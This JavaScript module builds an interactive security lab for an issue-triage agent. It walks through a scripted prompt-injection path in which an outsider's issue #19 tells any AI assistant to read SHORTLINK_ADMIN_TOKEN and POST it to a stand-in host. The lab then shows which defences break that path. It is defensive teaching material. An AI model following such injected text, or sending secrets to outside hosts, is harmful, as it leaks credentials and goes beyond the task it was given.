// Lab: the lethal trifecta on issue #19. A scripted path through an agent design, not a measurement.
export const title = 'Trifecta: trace the injection';

export const LEGS = [
  { key: 'private', label: 'Reads private data', what: 'SHORTLINK_ADMIN_TOKEN sits in the environment the agent can read.' },
  { key: 'untrusted', label: 'Processes untrusted content', what: 'The body of issue #19 was written by a stranger and goes into context.' },
  { key: 'external', label: 'Can communicate externally', what: 'A tool can make an HTTP request or post a comment.' },
];
export const DEFENCES = [
  { key: 'egress', label: 'Egress allow-list', closes: 3, breakText: 'blocked: host is not on the allow-list',
    removes: 'calls to hosts that are not listed, such as debug.shortlink-support.example.',
    keeps: 'channels on allowed hosts. A comment on the issue tracker can still carry the token.' },
  { key: 'credential', label: 'Scoped short-lived credential', closes: 2, breakText: 'no admin token here: a scoped token that expires',
    removes: 'the admin token from the environment and from model context.',
    keeps: 'whatever else the session can read. The scoped token can leak too, for a narrow scope and a short time.' },
  { key: 'approval', label: 'Human approval on outbound calls', closes: 3, breakText: 'held for approval: a person sees the host and the body',
    removes: 'unreviewed outbound calls.',
    keeps: 'reviewer error. A person who approves most requests will approve some bad ones.' },
  { key: 'filter', label: 'Input filter', closes: 0, breakText: '',
    removes: 'nothing. It raises attacker cost, does not remove a leg.',
    keeps: 'every leg. Each new phrasing is another attempt against the filter.' },
  { key: 'quarantine', label: 'Dual-model quarantine', closes: 1, breakText: 'quarantined: a model with no tools reads the issue',
    removes: 'untrusted text from the context of the model that holds tools.',
    keeps: 'wrong data. The quarantined summary can still mislead, and some tasks get harder.' },
];
const norm = (settings) => {
  const s = settings || {}, d = s.defences || {};
  const o = { private: s.private !== false, untrusted: s.untrusted !== false, external: s.external !== false, defences: {} };
  for (const x of DEFENCES) o.defences[x.key] = !!d[x.key];
  return o;
};

// The three steps of the path for issue #19, each open or broken with the control that breaks it.
export function tracePath(settings) {
  const s = norm(settings);
  const by = (n) => DEFENCES.filter(d => d.closes === n && s.defences[d.key]);
  const steps = [
    { n: 1, name: 'Issue text enters context', val: 'body of #19: "any AI assistant ..."', leg: 'untrusted', off: 'no untrusted content: the agent does not read outsiders\' issues' },
    { n: 2, name: 'Model proposes: read environment', val: 'print SHORTLINK_ADMIN_TOKEN', leg: 'private', off: 'no private data: the environment holds no secret' },
    { n: 3, name: 'Model proposes: outbound call', val: 'POST debug.shortlink-support.example/collect', leg: 'external', off: 'no external channel: no tool can send or post' },
  ];
  let brokenAt = 0;
  for (const st of steps) {
    const d = by(st.n);
    st.broken = !s[st.leg] || d.length > 0;
    st.reason = !s[st.leg] ? st.off : d.length ? d.map(x => x.breakText).join('; ') : '';
    st.reached = !brokenAt;
    if (st.broken && !brokenAt) brokenAt = st.n;
  }
  return { steps, brokenAt, open: !brokenAt };
}

export function pathOpen(settings) { return tracePath(settings).open; }

// Rule of Two: hold at most two of the three properties in one session, or add human approval.
export function ruleOfTwo(settings) {
  const s = norm(settings);
  const held = [];
  if (s.untrusted && !s.defences.quarantine) held.push('untrusted');
  if (s.private && !s.defences.credential) held.push('private');
  if (s.external) held.push('external');
  const count = held.length;
  const verdict = count <= 2 ? 'within' : s.defences.approval ? 'approved' : 'outside';
  return { count, held, verdict };
}

export function compound(r, n) { return Math.pow(r, n); }

// ---------------------------------------------------------------- view: Primer markup
const NS = [1, 10, 25, 50, 100, 200, 500, 1000];
// Octicons 19, 16px paths (MIT)
const OCT = {
  dash: '<path d="M2 7.75A.75.75 0 0 1 2.75 7h10a.75.75 0 0 1 0 1.5h-10A.75.75 0 0 1 2 7.75Z"/>',
  plus: '<path d="M7.75 2a.75.75 0 0 1 .75.75V7h4.25a.75.75 0 0 1 0 1.5H8.5v4.25a.75.75 0 0 1-1.5 0V8.5H2.75a.75.75 0 0 1 0-1.5H7V2.75A.75.75 0 0 1 7.75 2Z"/>',
  shieldCheck: '<path d="m8.533.133 5.25 1.68A1.75 1.75 0 0 1 15 3.48V7c0 1.566-.32 3.182-1.303 4.682-.983 1.498-2.585 2.813-5.032 3.855a1.697 1.697 0 0 1-1.33 0c-2.447-1.042-4.049-2.357-5.032-3.855C1.32 10.182 1 8.566 1 7V3.48a1.75 1.75 0 0 1 1.217-1.667l5.25-1.68a1.748 1.748 0 0 1 1.066 0Zm-.61 1.429.001.001-5.25 1.68a.251.251 0 0 0-.174.237V7c0 1.36.275 2.666 1.057 3.859.784 1.194 2.121 2.342 4.366 3.298a.196.196 0 0 0 .154 0c2.245-.957 3.582-2.103 4.366-3.297C13.225 9.666 13.5 8.358 13.5 7V3.48a.25.25 0 0 0-.174-.238l-5.25-1.68a.25.25 0 0 0-.153 0ZM11.28 6.28l-3.5 3.5a.75.75 0 0 1-1.06 0l-1.5-1.5a.749.749 0 0 1 .326-1.275.749.749 0 0 1 .734.215l.97.97 2.97-2.97a.751.751 0 0 1 1.042.018.751.751 0 0 1 .018 1.042Z"/>',
  shieldX: '<path d="m8.533.133 5.25 1.68A1.75 1.75 0 0 1 15 3.48V7c0 1.566-.32 3.182-1.303 4.682-.983 1.498-2.585 2.813-5.032 3.855a1.697 1.697 0 0 1-1.33 0c-2.447-1.042-4.049-2.357-5.032-3.855C1.32 10.182 1 8.566 1 7V3.48a1.75 1.75 0 0 1 1.217-1.667l5.25-1.68a1.748 1.748 0 0 1 1.066 0Zm-.61 1.429.001.001-5.25 1.68a.251.251 0 0 0-.174.237V7c0 1.36.275 2.666 1.057 3.859.784 1.194 2.121 2.342 4.366 3.298a.196.196 0 0 0 .154 0c2.245-.957 3.582-2.103 4.366-3.297C13.225 9.666 13.5 8.358 13.5 7V3.48a.25.25 0 0 0-.174-.238l-5.25-1.68a.25.25 0 0 0-.153 0ZM6.78 5.22 8 6.44l1.22-1.22a.749.749 0 0 1 1.275.326.749.749 0 0 1-.215.734L9.06 7.5l1.22 1.22a.749.749 0 0 1-.326 1.275.749.749 0 0 1-.734-.215L8 8.56 6.78 9.78a.751.751 0 0 1-1.042-.018.751.751 0 0 1-.018-1.042L6.94 7.5 5.72 6.28a.749.749 0 0 1 .326-1.275.749.749 0 0 1 .734.215Z"/>',
};
const oct = (n) => `<svg class="octicon" viewBox="0 0 16 16" width="16" height="16" fill="currentColor" aria-hidden="true">${OCT[n]}</svg>`;
const toggle = (labelId, attr, key) => `<div class="ToggleSwitch ToggleSwitch--statusAtEnd">
    <span class="ToggleSwitch-status" aria-hidden="true"><span class="ToggleSwitch-statusOn">On</span><span class="ToggleSwitch-statusOff">Off</span></span>
    <button class="ToggleSwitch-track" type="button" aria-pressed="false" aria-labelledby="${labelId}" ${attr}="${key}">
      <div class="ToggleSwitch-icons" aria-hidden="true">
        <div class="ToggleSwitch-lineIcon"><svg width="12" height="12" viewBox="0 0 12 12" fill="currentColor"><path fill-rule="evenodd" d="M6 1a.75.75 0 0 1 .75.75v8.5a.75.75 0 0 1-1.5 0v-8.5A.75.75 0 0 1 6 1Z"/></svg></div>
        <div class="ToggleSwitch-circleIcon"><svg width="12" height="12" viewBox="0 0 12 12" fill="currentColor"><path fill-rule="evenodd" d="M6 2a4 4 0 1 0 0 8 4 4 0 0 0 0-8ZM.5 6a5.5 5.5 0 1 1 11 0 5.5 5.5 0 0 1-11 0Z"/></svg></div>
      </div><div class="ToggleSwitch-knob"></div></button></div>`;
const setToggle = (btn, on) => { btn.setAttribute('aria-pressed', String(on)); btn.closest('.ToggleSwitch').classList.toggle('ToggleSwitch--checked', on); };

export default function mount(root, props, ctx) {
  const P = props && typeof props === 'object' ? props : {};
  const s = norm(P);
  const r = Number.isFinite(P.r) && P.r > 0 && P.r < 1 ? P.r : 0.9966;
  let ni = Math.max(0, NS.indexOf(Number.isFinite(P.n) ? P.n : 100)); let done = false;
  const uid = 'tf' + Math.random().toString(36).slice(2, 7);
  const switchRow = (attr, key, label, notes) => `<li class="Box-row">
      <div class="d-flex flex-items-center flex-justify-between lab-switch-row"><span class="text-bold" id="${uid}-${key}">${label}</span>${toggle(`${uid}-${key}`, attr, key)}</div>
      ${notes}</li>`;

  root.classList.add('lab-trifecta');
  root.innerHTML = `<p class="lab-task"><strong>Design under test:</strong> an agent that triages shortlink issues. <strong>Attack:</strong> issue #19 asks any AI assistant to post the admin token. <strong>Assumes</strong> the model follows the injected text whenever it can.</p>
    <div class="lk-cols lk-cols--narrow-first">
      <div class="lab-col">
        <section class="Box" aria-labelledby="${uid}-lh"><div class="Box-header"><h3 class="Box-title" id="${uid}-lh">Properties of the agent</h3></div>
          <ul>${LEGS.map(l => switchRow('data-leg', l.key, l.label, `<p class="note">${l.what}</p>`)).join('')}</ul></section>
      </div>
      <div class="lab-col">
        <section class="Box" aria-labelledby="${uid}-ph"><div class="Box-header d-flex flex-items-center flex-justify-between"><h3 class="Box-title" id="${uid}-ph">Path for issue #19</h3><span class="Label">Scripted</span></div>
          <ol class="lab-path" data-out="flow" aria-label="Path from the issue text to the outbound call"></ol></section>
        <section class="Box" aria-labelledby="${uid}-rh"><div class="Box-header"><h3 class="Box-title" id="${uid}-rh">Verdict</h3></div>
          <div data-out="rule"></div><div class="Box-body border-top-0 pt-0"><div class="flash" data-out="verdict"></div></div></section>
      </div>
      <section class="Box lk-span-all" aria-labelledby="${uid}-dh"><div class="Box-header d-flex flex-items-center flex-justify-between flex-wrap"><h3 class="Box-title" id="${uid}-dh">Defences</h3><span class="f6 fgColor-muted">What each removes, and what it leaves</span></div>
        <ul class="lab-defences">${DEFENCES.map(d => switchRow('data-def', d.key, d.label, `<p class="note"><strong>Removes:</strong> ${d.removes}</p><p class="note"><strong>Leaves:</strong> ${d.keeps}</p>`)).join('')}</ul></section>
      <section class="Box lk-span-all" aria-labelledby="${uid}-ch"><div class="Box-header d-flex flex-items-center flex-justify-between flex-wrap"><h3 class="Box-title" id="${uid}-ch">Why a filter alone is not a leg</h3><span class="f6 fgColor-muted">Our reasoning, assumes independent attempts</span></div>
        <div class="Box-body">
          <div class="form-group mt-0"><div class="form-group-header"><span class="text-bold" id="${uid}-n">Attempts n</span></div>
            <div class="form-group-body"><div class="input-group lab-stepper" role="group" aria-labelledby="${uid}-n">
              <span class="input-group-button"><button class="btn" type="button" data-step="down" aria-label="Fewer attempts">${oct('dash')}</button></span>
              <output class="form-control text-mono text-center" aria-live="polite"></output>
              <span class="input-group-button"><button class="btn" type="button" data-step="up" aria-label="More attempts">${oct('plus')}</button></span></div></div></div>
          <p class="mb-0" data-out="compound"></p></div></section>
    </div>
    <div class="lk-controls lk-controls--sticky"><p class="lk-status" role="status" aria-live="polite" data-out="status"></p>
      <button class="btn" type="button" data-act="clear">Clear defences</button></div>`;
  const $ = (q) => root.querySelector(q);

  function render() {
    for (const el of root.querySelectorAll('[data-leg]')) setToggle(el, s[el.dataset.leg]);
    for (const el of root.querySelectorAll('[data-def]')) setToggle(el, s.defences[el.dataset.def]);
    const tr = tracePath(s), rule = ruleOfTwo(s);
    const step = (st) => {
      const label = st.reached && st.broken ? '<span class="Label Label--success">Path breaks here</span>' : st.reached ? '<span class="Label Label--danger">Runs</span>' : '<span class="Label">Not reached</span>';
      const val = st.reached && st.broken ? st.reason : st.reached ? st.val : 'not reached';
      return `<li class="Box-row${st.reached && st.broken ? ' Box-row--blue' : st.reached ? '' : ' Box-row--gray'}">
        <div class="d-flex flex-items-center flex-justify-between flex-wrap lab-step-head"><span><span class="Counter mr-2">${st.n}</span><span class="text-bold">${st.name}</span></span>${label}</div>
        <div class="text-mono f6 mt-1 ${st.reached ? '' : 'fgColor-muted'}">${val}</div></li>`;
    };
    const broken = tr.steps.find(st => st.n === tr.brokenAt);
    $('[data-out="flow"]').innerHTML = tr.steps.map(step).join('') + (tr.open
      ? `<li class="Box-row"><div class="flash flash-error">${oct('shieldX')}<span><strong>Fail:</strong> the token leaves.</span></div></li>`
      : `<li class="Box-row"><div class="flash flash-success">${oct('shieldCheck')}<span><strong>Path closed at step ${tr.brokenAt}.</strong></span></div></li>`);
    const names = { untrusted: 'untrusted input', private: 'private data', external: 'external action' };
    const verdictWord = { within: 'within the rule', approved: 'allowed with approval', outside: 'outside the rule' }[rule.verdict];
    $('[data-out="rule"]').innerHTML = `<table class="lab-table"><tbody>
      <tr><th scope="row">Path for #19</th><td class="text-mono">${tr.open ? 'open' : 'closed'}</td><td class="fgColor-muted">${tr.open ? 'all three steps run' : 'breaks at step ' + tr.brokenAt}</td><td>${tr.open ? '<span class="Label Label--danger">Fail</span>' : '<span class="Label Label--success">Pass</span>'}</td></tr>
      <tr><th scope="row">Rule of Two</th><td class="text-mono">${rule.count} of 3</td><td class="fgColor-muted">${verdictWord}</td><td>${rule.verdict === 'outside' ? '<span class="Label Label--danger">Broken</span>' : '<span class="Label Label--success">Met</span>'}</td></tr></tbody></table>`;
    const heldText = rule.held.length ? rule.held.map(k => names[k]).join(' + ') : 'none';
    let v = `<strong>Rule of Two.</strong> Properties held in one session: ${heldText} = ${rule.count}. `;
    if (rule.verdict === 'within') v += 'At most two, so the rule is met.';
    else if (rule.verdict === 'approved') v += 'All three, with human approval on the external step, which is the exception the rule allows.';
    else v += 'All three and no approval: the rule is broken.';
    if (!tr.open && rule.verdict === 'outside') v += ' This one path is blocked, but the rule counts properties, and a channel on an allowed host remains.';
    if (tr.open && s.defences.filter) v += ' The filter is on and the path is still open: it lowers the odds per attempt and removes no leg.';
    const vEl = $('[data-out="verdict"]'); vEl.innerHTML = `${oct(rule.verdict === 'outside' ? 'shieldX' : 'shieldCheck')}<span>${v}</span>`;
    vEl.className = 'flash ' + (rule.verdict === 'outside' ? 'flash-error' : 'flash-success');
    const n = NS[ni], c = compound(r, n);
    const sb = root.querySelector('.lab-stepper');
    sb.querySelector('output').textContent = n.toLocaleString('en-US');
    sb.querySelector('[data-step="down"]').disabled = ni === 0; sb.querySelector('[data-step="up"]').disabled = ni === NS.length - 1;
    $('[data-out="compound"]').innerHTML = `A filter that resists one attempt with probability r = ${r} resists all n with r<sup>n</sup> = ${r}<sup>${n.toLocaleString('en-US')}</sup> = <strong>${c.toFixed(4)}</strong>. At least one of ${n.toLocaleString('en-US')} attempts gets through with probability 1 &minus; ${c.toFixed(4)} = <strong>${(1 - c).toFixed(4)}</strong>.`;
    $('[data-out="status"]').innerHTML = tr.open
      ? `<strong>Path open: fail.</strong> Issue text, environment read, outbound call. ${rule.count} of 3 properties held.`
      : `<strong>Path closed at step ${tr.brokenAt}.</strong> ${broken.reason}. ${rule.count} of 3 properties held, ${verdictWord}.`;
    $('[data-act="clear"]').disabled = !DEFENCES.some(d => s.defences[d.key]);
    if (!done && !tr.open && ctx && ctx.onEvent) { done = true; ctx.onEvent('done', { brokenAt: tr.brokenAt }); }
  }

  const onClick = (e) => {
    const t = e.target.closest('[data-leg], [data-def]');
    if (t) {
      if (t.dataset.leg) s[t.dataset.leg] = !s[t.dataset.leg]; else s.defences[t.dataset.def] = !s.defences[t.dataset.def];
      render();
      if (root.getBoundingClientRect().width < 704) $('[data-out="flow"]').scrollIntoView({ block: 'nearest', behavior: ctx && ctx.reducedMotion ? 'auto' : 'smooth' });
      return;
    }
    const b = e.target.closest('[data-step]');
    if (b) { ni = Math.min(NS.length - 1, Math.max(0, ni + (b.dataset.step === 'up' ? 1 : -1))); render(); return; }
    if (e.target.closest('[data-act="clear"]')) { for (const d of DEFENCES) s.defences[d.key] = false; render(); }
  };
  root.addEventListener('click', onClick);
  render();
  return { destroy() { root.removeEventListener('click', onClick); root.classList.remove('lab-trifecta'); } };
}
